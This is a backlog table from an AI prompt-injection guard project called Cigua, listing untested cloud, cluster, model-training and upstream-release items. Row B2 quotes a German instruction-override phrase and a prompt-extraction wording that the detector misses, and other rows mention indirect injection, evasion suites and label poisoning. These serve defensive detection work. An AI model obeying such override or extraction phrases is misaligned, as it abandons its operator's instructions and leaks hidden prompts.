| B30 | account | medium | The Sentinel and Security Lake paths have not run | `sentinel-dcr.yaml`, `sentinel-eventhub.yaml` and `securitylake-firehose.yaml` with their ARM and CloudFormation templates are checked statically only. The collector still has no Logs Ingestion API exporter and cannot write Parquet. Security Lake documents OCSF 1.3 and earlier for custom sources; Cigua emits 1.8.0 | Decided 2026-12-07 (D16): OCSF 1.3 for Security Lake only, through the Firehose path; Sentinel uses `otlphttp` with `azure_auth`; build the config part with prompt P17, then run each once against a real account and confirm the stream name, the Firehose handling of `unmapped` and the bucket policy Plan step 10 in [live-testing-and-training.md](live-testing-and-training.md). |
| B353 | account | medium | cloud-guardrails: the GetGuardrail and GetTemplate mapping is checked against fakes only | `CIGUA_CLOUD_GUARDRAILS_VERIFY` (2026-12-17) maps the fields of the AWS and Google API references (Bedrock `contentPolicy`, `topicPolicy`, `wordPolicy`, `sensitiveInformationPolicy` with their `inputEnabled`/`outputEnabled`, `contextualGroundingPolicy`; Model Armor `filterConfig`); a field a live reply names otherwise, or a filter the docs do not list, makes refuse mode refuse a correct list or confirm a wrong one | Read a live guardrail version and template once (needs `bedrock:GetGuardrail` in an AWS account and `modelarmor.templates.get` in a GCP project), record them as fixtures in `config_test.go` and fix the mapping Plan step 5 in [live-testing-and-training.md](live-testing-and-training.md): two free reads, recorded. |
| B32 | account | low | Vendor paths are tested against fakes, not live services | Real Bedrock, Gemini, Azure, Cohere, guardrail and SIEM calls need accounts; the SIEM e2e has not run locally (no Docker, collector download not permitted in the session) | Run `hack/e2e/siem.sh` in CI (wired); a recorded-fixture run against each live service once accounts exist Plan steps 1 to 9 in [live-testing-and-training.md](live-testing-and-training.md), after the opt-in recorder (`internal/livetest`) is written. |
| B33 | account | low | Framework, registry and cloud gaps left after Phase 11 | Since 2026-12-11 OCI layers are unpacked, Docker credential helpers and HTTPS proxies are used, MLflow aliases resolve, CG-POS-006 covers AWS and Azure, and AG2 1.x and Semantic Kernel streamed results have hooks. Left: `custodian validate` has not run on the Azure, GCP, AWS and new IAM policies (no CI step runs it); goose was not run; Vertex AI Agent Engine and Vector Search have no Custodian resource type; MLflow artifact stores the tracking server does not proxy stay refused by decision | Run `custodian validate` (and a dry run against an account) when the tool is available; run goose; re-check Custodian for Vertex AI types Plan step 8 in [live-testing-and-training.md](live-testing-and-training.md). |
| B347 | account | low | Python SDK: the real Claude Code run covers six built-in tools | `hack/e2e/sdk-frameworks.sh` checks Bash, Read, Write, Edit, Grep and Glob; other tools (WebFetch, NotebookEdit, Task, ...) may have output schemas that refuse a withheld replacement | Add them to `sdk/python/tests-frameworks/test_claude_agent_sdk.py` |
| B239 | cluster or Docker | medium | The kind e2e does not run the chart's default plugin mTLS | `phase8-helm`, `upgrade`, `state-shared` and `phase15-multimodal` set `plugins.tls=false`; the default path is checked only by `hack/chart-plugin-tls-test.sh` (templates) and unit tests | Install cert-manager and csi-driver-spiffe in kind and run `phase8-helm.sh` with `PLUGIN_TLS=true`; there, check that the guards patch `cigua-plugin-status` with their patch-by-name Role, that the operator's PolicyReports raise no CG-POS-021 for the Coraza ids the guards published (B575), and that a `helm upgrade` keeps the guards' keys (the chart renders the ConfigMap with `data: {}`) |
| B286 | cluster or Docker | medium | The asr-extractor audio-only build is not verified (G6) | The Dockerfile builds an audio-only FFmpeg, but ADR-0014 still lists it as an option, the plugin README and `plugins/index.yaml` describe the bundled wheel, and no image license check is recorded | Build the image, list its libraries to show no GPL, amend ADR-0014, update the README and index |
| B299 | cluster or Docker | medium | A campaign Workflow with the token off has not run on a live Argo | ADR-0051 sets `automountServiceAccountToken: false` and `executor.serviceAccountName: cigua-redteam-executor`; Argo then mounts the executor token from the Secret `cigua-redteam-executor.service-account-token` into its init and wait containers. The e2e checks the rendered CronWorkflow with a server dry run only, and only when the kube context has the Argo CRDs | Install Argo v4.1.7 and the chart on kind, run a one-shot campaign against the mock LLM, and check that the report reaches status and the campaign container has no token |
| B301 | cluster or Docker | medium | The shared flow store has not run with two guards on a NATS cluster | P6 tested the JetStream adapter against an embedded single NATS server (contract, two attached replicas, loss and forgery) and measured it against local servers. No test runs two guard pods behind Envoy with a three-node NATS cluster, a leader failover or a NATS restart | On kind: NATS 2.14 or later (three servers), the chart with `guard.flowStore.backend: jetstream` and two guards. Taint a session through one replica and check that its sensitive call is held on the other; kill the stream leader mid-run and check that every failure is a fail-closed hold |
| B434 | cluster or Docker | medium | A 32 MiB request has not run through the shipped gateways | Since 2026-12-10 `deploy/envoy`, `deploy/gateway` and the guard's ext_proc gRPC server allow a 32 MiB request (chart test and config validation only); `hack/e2e/manifests/gateway-e2e.yaml` still uses Envoy Gateway's 32 KiB default | Send a 32 MiB request through both shipped gateways in the kind e2e, and add `requestBuffer` to the e2e manifest |
| B439 | cluster or Docker | medium | Windowed vendor streams have no real-Envoy e2e | `hack/e2e/streaming.sh` covers Chat only; STREAMED mode with `application/vnd.amazon.eventstream` and with Gemini CRLF SSE is untested against Envoy | Add Bedrock and Gemini cases to the e2e |
| B529 | cluster or Docker | medium | Scanner Jobs have not run on a live cluster | Image volumes, the NetworkPolicies, pod-log reading and TTL cleanup of the worker's scanner Jobs (B274) are tested with a fake client only | A `hack/e2e` scanner-Jobs script on kind with Kubernetes 1.35 or later and containerd 2.1 or later |
| B430 | cluster or Docker | medium | `networkPolicies.ambient` and an Istio waypoint are not run on a cluster | B428 is rendered and checked with `helm template` only: whether the HBONE rules (from each policy's own peers on the console, plugin, store and worker policies) and the probe address let the pods become ready and talk under ambient was not run, and the components row proves only that the guard runs in an ambient mesh, not that a waypoint calls it through ext_proc | Run `hack/e2e/components.sh istio` with `networkPolicies.enabled=true` and `networkPolicies.ambient=true`, then add a waypoint and ext_proc scenario to `check_istio` |
| B17 | cluster or Docker | low | The Helm `bench` CronJob has not run on kind | Shadow mode, sampling, `bench check` and the feedback API are covered by `hack/e2e/lifecycle.sh` (no containers); the chart path is checked only with `helm template` | Add `bench.enabled` to `hack/e2e/phase8-helm.sh` once Docker responds |
| B22 | cluster or Docker | low | The streaming e2e ran on a local Envoy binary, not the container | Docker Desktop did not respond during the session | Run `hack/e2e/streaming.sh` once with Docker to cover the image path |
| B36 | cluster or Docker | low | The component matrix's cluster rows have never run | Since 2026-12-10 the compat workflow's `components` job tests Envoy Gateway, Kyverno, Argo Workflows, Istio ambient and OPA at N-1 and N; only the OPA rows have run (Docker was down), and the Istio row will likely fail on the chart's NetworkPolicies (B428) | Watch the first scheduled run and fix what it shows |
| B47 | cluster or Docker | low | installer, CI templates, SIEM configs: H-4 deferred | Outage and restart persistence is checked statically only; an e2e scenario could not be written reliably without running the collector. | SIEM e2e: stop the intake fake, post, restart the collector, and check the queued event is delivered (hack/e2e/siem.sh). |
| B53 | cluster or Docker | low | The chart CRD guard's refusal is tested through the helper, not through a real `helm upgrade` | `lookup` needs a cluster; no Docker here | Add a `helm upgrade --dry-run=server` check before the CRD apply in `hack/e2e/upgrade.sh` |
| B236 | cluster or Docker | low | The downstream-connection session source is not built | AgentPolicy `a2aBinding: session` is built (2026-12-10). The gateway connection source is designed (ADR-0044 amendment 3: `connection.id` with the node, source address and gateway peer, HMAC'd into a `conn:` id behind `-session-from-connection`), but what Envoy and Envoy Gateway send has not been checked | Check the attributes on a live Envoy and Envoy Gateway, then build it |
| B279 | cluster or Docker | low | The calibration loop has no Phase 12 exit e2e | Since 2026-12-10 `cigua bench calibrate` turns sweep results into a SecurityProfile threshold change; the Phase 12 exit criterion (a labelled false positive produces a calibrated profile change and a regression case) has not run end to end on a cluster | Add the exit e2e on kind |
| B289 | cluster or Docker | low | No timed fresh-cluster quick start (L5) | The README's Kubernetes quick start is not scripted on a new kind cluster, and "Helm install to first blocked attack" is not measured | Script it, time it, and put the number in the README |
| B290 | cluster or Docker | low | Four e2e scripts never run in CI | phase15-multimodal (needs tesseract, Java Tika, ffmpeg and macOS `say`; heavy extractor setup), phase17-containment (kind with Tetragon and SPIRE; not sized for a runner yet), state-shared (kind, helm; fits, but follows the phase8 cluster) and streaming (B22; go, python3, Docker; fits). crd-rules already runs inside phase3-admission.sh; lifecycle, phase18-session and query run in the nightly `local` job since 2026-12-07 | Add state-shared to the `cluster` job and streaming to `local`, then phase17 once its runtime is known; phase15 stays manual unless the extractor tools are installed in the job |
| B302 | cluster or Docker | low | The shared flow store costs throughput under load | Measured 2026-12-07 on one laptop (guard, NATS and load generator on 10 cores): 16 clients drop from about 10,000 to 3,700 inspections/s with one NATS replica and to about 1,900 with three. p99 rises from 4 ms to 18 to 27 ms. Each record is a leader read plus a compare-and-swap write | Measure on separate nodes first. If it holds, batch the records of one request into one write per label key, and skip the read when this replica holds the key's latest revision. Make jetstream the chart default for more than one replica only after that (amendment 4) |
| B367 | cluster or Docker | low | The SIEM Docker and kind e2e runs were not repeated after the last changes | Docker was down: the full `hack/e2e/siem.sh` last passed before its certificate helper moved from `pki_svid` to `pki_cert` (same `DNS:localhost` name), and `hack/e2e/siem-k8s.sh` passed 8/8 on kind before a docs-only rebase. The nightly e2e job runs both | Run both once Docker is up (or watch the next nightly), and check that `kind get clusters` lists no leftover `cigua-b128` |
| B371 | cluster or Docker | low | The SIEM manifest's NetworkPolicy is tested on kindnet only | Label-based ingress and 443-only egress can behave differently on Cilium or Calico | Run `hack/e2e/siem-k8s.sh` on a second CNI in the nightly run |
| B386 | cluster or Docker | low | No kind e2e for the operator without Kyverno or Argo | B358 and B359 are reproduced with fake informers in a real manager, not on a cluster | An e2e step: install the chart without Kyverno, check the operator stays up past 2 minutes and the ScanPolicy shows `KyvernoNotInstalled`; install Kyverno, check `Rendered`; delete `cigua-<name>` and check it comes back |
| B422 | cluster or Docker | low | The Bench guard gate runs one exchange at a time | `ci-gate.sh` has run at `--concurrency 1` since the B233 failure; with one timeout per window, `ok-512k-document` should hold on the 2-vCPU runner | Run the gate at `--concurrency 4` on the runner a few times and switch back if the sample stays allowed |
| B423 | cluster or Docker | low | Window throughput on cloud nodes is not measured | The B233 sizing comes from a laptop (0.3 to 0.4 s a window for Coraza on one core); the chart sets CPU requests but no limits, and cloud vCPUs may be slower | Run `cigua bench guard` with the chart defaults on a kind or cloud node and record per-window times in docs/operations.md |
| B442 | cluster or Docker | low | `hack/e2e/crd-rules.sh` has not run against the failureModes rules | B426's CEL rules were compiled and checked in process only, not on an API server (no Docker when they were added) | Run `phase3-admission.sh` on kind |
| B482 | cluster or Docker | low | JetStream A2A renewals write three keys per owner use | The owner's index key can reach about 160 KB at 10,000 bindings; the latency cost is not measured | Measure with the B302 load baseline; consider a renewal slack that keeps "expired bindings make room" |
| B35 | console redesign merged | low | The Go package is still `api/v1alpha1` | It holds the `v1beta1` types; the name misleads and every importer would change in a rename | Rename to `api/v1beta1` in one mechanical change (`gofmt -r`/sed over imports), when no other session has open edits |
| B305 | console redesign merged | low | Three inbound HTTP adapters copy a JSON writer | `adapters/inbound/console` and `adapters/inbound/httpapi` each keep a `writeJSON`, and the broker's `reply` writes JSON with `no-store`. The console redesign (separate branch) rewrites the console package, so moving it now would conflict | After the console redesign merges, add `internal/httpjson` and move all three onto it in one change. Rerun dupl at threshold 60 with a scratch config before a release |
| B2 | model training | medium | v3 regressions on real attacks | v3 misses "spell-check and print above prompt" and formal German overrides ("Ignorieren Sie die obigen Angaben"); deepset-pi recall fell from 0.85 to 0.62 and the cycle gate failed | Add templates for prompt-extraction wording and formal German (Sie-form) overrides in `scripts/synthetic.py` Reviewed on 2026-12-18: the uncommitted data builder holds out the whole `jailbreak-train` source (435 attacks, 968 benign) and whole template families for validation. That removes the only real jailbreak corpus from training, which bears on this row: measure deepset-pi and jailbreak-cls recall with and without it before adding templates. |
| B262 | model training | medium | No multilingual prompt-injection model; bracketed indirect injection missed (F3, F9) | No per-language thresholds (B5 is partial); F9 is in `bench/reports/2026-12-02-after-fixes.md` | Run a multilingual model through the ADR-0017 cycle; add BIPIA-style samples. Prompts P8 (native German overrides, visible-prose and tool-result injections) and P18 (envelope, position and evasion suite). |
| B281 | model training | medium | Feedback labels have no audit against a trained-in poisoning pattern | Since 2026-12-10 a quorum of two reviewers guards high-severity ids, reporter bursts and label flips (ADR-0035 amendment); a label audit that would catch subtler poisoning needs model work | Next step: a label audit in a frozen embedding space, judged by retraining |
| B3 | model training | low | Persona hard negatives are too broad | They likely taught "act as / Sie als" is benign even when the request is off-task | Fewer persona templates, and persona plus override positives as contrast |
| B4 | model training | low | v3 trained for 2 of 3 epochs | MPS ran out of memory on the last step (other processes held about 15 GB) | Retrain with `--batch 8`, or on a rented GPU (`make cycle` with `CANDIDATE=`) Reviewed on 2026-12-18: the uncommitted `train.py` defaults to `--batch 8` and can `--resume` from an epoch checkpoint, so the out-of-memory stop is recoverable; no run has been made with it. |
| B5 | model training | low | Cloud GPU runs and the mdeberta-v3-base experiment | Larger model, unfrozen embeddings, seed and learning-rate sweeps need a GPU | Decided 2026-12-07 (D11): Modal or Hugging Face Jobs; try mmBERT-base beside mDeBERTa; build with prompt P10 (ADR-0017 amendment) |
| B9 | model weights | medium | Publish the model weights | Plugin 0.4.0 needs `CIGUA_MODEL_PI3=<dir>` until the weights are published (modelcar or Hugging Face) | Decided 2026-12-07 (D12): Hugging Face Hub, signed with OpenSSF Model Signing, mirrored as an OCI modelcar image; build with prompt P10 (ADR-0017 amendment) |
| B21 | model weights | medium | Flagged-only translation never adds a detection | An attack that only the translation reveals is missed in the default mode; none were measured on current suites | Keep `CIGUA_TRANSLATE_WHEN=always` for recall-first profiles; recheck when B6 exists |
| B261 | model weights | medium | ML detectors are slow on CPU (F5) | About 600 ms p95 against the 50 ms per-detector budget ([load baseline](operations.md#load-baseline)) | Serve ml-detectors through KServe (ADR-0013) or a quantized model and measure with Bench. A calibrated cascade (the small model decides alone outside an uncertain band) is a second route. |
| B20 | model weights | low | Translation latency on GPU-less hosts is still 0.3 s per flagged message | `CIGUA_MODEL_MT_CT2` (CTranslate2 int8) cut it from 0.73 s to 0.30 s p50 with no decision change on 113 prompts; the default still uses transformers, because the converted model must be provided | Ship the converted model with the plugin image (or a modelcar) and make CT2 the default; GPU serving for larger deployments |
| B176 | upstream release | high | No Kyverno or SPIRE release vendors a fixed cosign (S-SC-2, narrowed on 2026-12-07) | The e2e pins the Kyverno chart 3.10.0 and the SPIRE charts 0.31.1 and spire-crds 0.6.1. Kyverno v1.20.0 (2026-11-12) and its main branch vendor cosign v3.1.3, and SPIRE 1.16.0 (2026-11-05) v3.1.4; GHSA-m887-h3mp-ww97 and three related advisories (2026-12-03) are fixed in cosign v3.1.6 (2026-11-25) | Decided 2026-12-07 (D8): wait, with a deadline of 2027-01-31 enforced by prompt P2; mitigation is restricted registry write access (threat model T6). Then raise `KYVERNO_CHART_VERSION` and `KYVERNO_COSIGN` in `phase3-admission.sh` at the first Kyverno release with cosign 3.1.6 or later; the same for SPIRE; the deadline is enforced: `phase3-admission.sh` and `phase17-containment.sh` fail after 2027-01-31 while the pins are below the floor (`hack/lib/pin-deadline.sh`; SPIRE: chart 0.31.1 or older, override `SPIRE_PIN_VERIFIED=1`). The upstream bump is still owed |
| B431 | upstream release | medium | The Kyverno N-1 row fails from 2027-02-01 | `phase3-admission.sh` fails once its 2027-01-31 cosign deadline passes, and chart 3.9.2 vendors cosign v3.1.2 | Move N-1 to a Kyverno chart that vendors cosign v3.1.6 or later before the deadline |
| B515 | upstream release | low | The Betterleaks wrapper refuses the 2.x report | Betterleaks v2 changes the JSON report to an object (`schema_version`, `findings`, `scan`); the wrapper fails closed, so Dependabot's v2 pull request will break the scanner | Map the v2 shape when that pull request arrives |
